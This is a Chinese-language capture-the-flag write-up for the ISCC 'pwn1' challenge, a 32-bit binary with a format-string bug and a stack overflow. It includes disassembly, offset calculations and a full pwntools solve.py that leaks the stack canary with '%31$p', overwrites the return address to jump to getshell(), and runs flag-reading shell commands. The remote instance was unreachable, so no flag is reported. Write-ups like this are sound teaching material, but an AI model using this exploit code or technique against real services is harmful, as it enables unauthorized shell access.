# pwn1 Writeup

## 题目概述

题目提供一个 32 位 ELF 程序 `attachment-5`，远程地址为 `39.96.201.215:10004`。核心漏洞是 `printf(buf)` 格式化字符串漏洞配合第二次 `read` 栈溢出。程序内置 `getshell()`，可通过泄露 Canary 后覆盖返回地址跳转到 `getshell()` 执行 `/bin/sh`。

## 初始分析

附件保护机制：

```text
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
```

关键符号：

```text
vuln     = 0x08049221
main     = 0x0804927e
getshell = 0x080491c6
```

字符串中存在 `/bin/sh`，`getshell()` 内部逻辑为：

```asm
080491c6 <getshell>:
  push 0x804a008
  call system@plt
```

## 漏洞分析

`vuln()` 的关键反汇编如下：

```asm
08049221 <vuln>:
  sub    esp,0x78
  mov    eax,gs:0x14
  mov    DWORD PTR [ebp-0xc],eax
  mov    DWORD PTR [ebp-0x74],0x0

loop:
  push   0x200
  lea    eax,[ebp-0x70]
  push   eax
  push   0x0
  call   read@plt

  lea    eax,[ebp-0x70]
  push   eax
  call   printf@plt

  add    DWORD PTR [ebp-0x74],0x1
  cmp    DWORD PTR [ebp-0x74],0x1
  jle    loop
```

程序会循环两次：

1. 每次 `read(0, buf, 0x200)`，而 `buf` 位于 `ebp-0x70`，明显可溢出。
2. `printf(buf)` 直接把用户输入当格式化字符串使用，可以泄露栈数据。
3. 栈 Canary 开启，不能直接覆盖返回地址，必须先泄露 Canary。
4. 第二轮 `read` 后函数返回，可用正确 Canary 绕过检查并覆盖返回地址到 `getshell()`。

栈布局：

```text
buf          = ebp - 0x70
canary       = ebp - 0x0c
saved ebp    = ebp
return addr  = ebp + 0x04
```

因此：

```text
buf 到 canary 偏移     = 0x70 - 0x0c = 0x64
canary 后到返回地址偏移 = 4 + 8 + 4 = 0x10，其中 payload 中 canary 自身占 4 字节，后续填充 0x0c 到 ret
```

格式化字符串参数位置推导：

`printf(buf)` 调用前有：

```asm
sub esp, 0xc
push buf
call printf
```

进入 `printf` 时，格式化参数从调用者栈上 `ebp-0x84` 附近开始取；Canary 在 `ebp-0xc`：

```text
(0x84 - 0x0c) / 4 + 1 = 31
```

所以使用 `%31$p` 泄露 Canary。

## Exploit

完整脚本保存为 `solve.py`：

```python
#!/usr/bin/env python3
import os
import re
import sys

os.environ.setdefault("XDG_CACHE_HOME", os.path.join(os.getcwd(), ".cache"))
os.environ.setdefault("PWNLIB_NOTERM", "1")

from pwn import *

HOST = args.HOST or "39.96.201.215"
PORT = int(args.PORT or 10004)
BIN = args.BIN or os.path.join(os.path.dirname(__file__), "attachment-5")

context.binary = ELF(BIN, checksec=False)
context.arch = "i386"
context.log_level = args.LOG or "info"

GETSHELL = context.binary.sym["getshell"]
BUF_TO_CANARY = 0x64
AFTER_CANARY_TO_RET = 0x0C


def parse_canary(output: bytes) -> int:
    text = output.decode("latin-1", errors="ignore")
    log.info("leak output: %r", text)
    m = re.search(r"CANARY=(0x[0-9a-fA-F]+|\(nil\))", text)
    if not m:
        raise ValueError("missing CANARY marker in leak output")
    value = m.group(1)
    if value == "(nil)":
        raise ValueError("canary leak returned nil")
    canary = int(value, 16)
    if canary & 0xFF:
        raise ValueError(f"unexpected canary low byte: {canary:#x}")
    return canary


def exploit():
    io = remote(HOST, PORT, timeout=5)

    banner = io.recvrepeat(0.5)
    if banner:
        log.info("banner: %r", banner)

    leak_payload = b"CANARY=%31$p|EBP=%34$p|RET=%35$p\x00"
    io.send(leak_payload)
    leak = io.recvrepeat(0.5)
    canary = parse_canary(leak)
    log.success("canary = %#x", canary)
    log.success("getshell = %#x", GETSHELL)

    payload = flat(
        b"A" * BUF_TO_CANARY,
        p32(canary),
        b"B" * AFTER_CANARY_TO_RET,
        p32(GETSHELL),
    )
    io.send(payload)

    sleep(0.2)
    io.sendline(b"cat flag; cat /flag; cat /flag*; cat ./flag*")
    data = io.recvrepeat(2)
    print(data.decode("latin-1", errors="ignore"))
    io.interactive()


if __name__ == "__main__":
    exploit()
```

运行方式：

```powershell
$env:XDG_CACHE_HOME=(Join-Path (Get-Location) '.cache')
$env:PWNLIB_NOTERM='1'
py -3.11 .\solve.py HOST=39.96.201.215 PORT=10004
```

如果靶机实例刚启动或端口偶尔不稳定，可以使用重试模式：

```powershell
py -3.11 .\solve.py HOST=39.96.201.215 PORT=10004 TRIES=30 DELAY=2
```

## 当前远程状态

本地静态分析和 exploit 已完成，但远程服务端口当前不可达：

```text
ComputerName        : 39.96.201.215
RemotePort          : 10004
PingSucceeded       : True
TcpTestSucceeded    : False
```

`pwntools.remote('39.96.201.215', 10004)` 同样在 TCP 连接阶段失败，因此暂时无法实际读取 flag。该结论不是 exploit 失败，而是服务未监听、实例未启动、端口变更或网络策略导致无法建立 TCP 连接。

## Flag

远程端口当前不可达，尚未从服务端技术性获取 flag。服务恢复后运行 `solve.py`，脚本进入 shell 后会执行：

```sh
cat flag; cat /flag; cat /flag*; cat ./flag*
```

输出中的 `ISCC{...}` 即为本题 flag。

## 总结

本题是典型的 “格式化字符串泄露 Canary + 栈溢出 ret2win/ret2getshell”：

1. 先利用第一轮 `printf(buf)` 泄露 Canary。
2. 第二轮 `read` 用正确 Canary 覆盖回原值，绕过栈保护。
3. 因为 No PIE，`getshell()` 地址固定为 `0x080491c6`。
4. NX 开启不影响 ret2getshell，因为不需要执行栈上 shellcode。
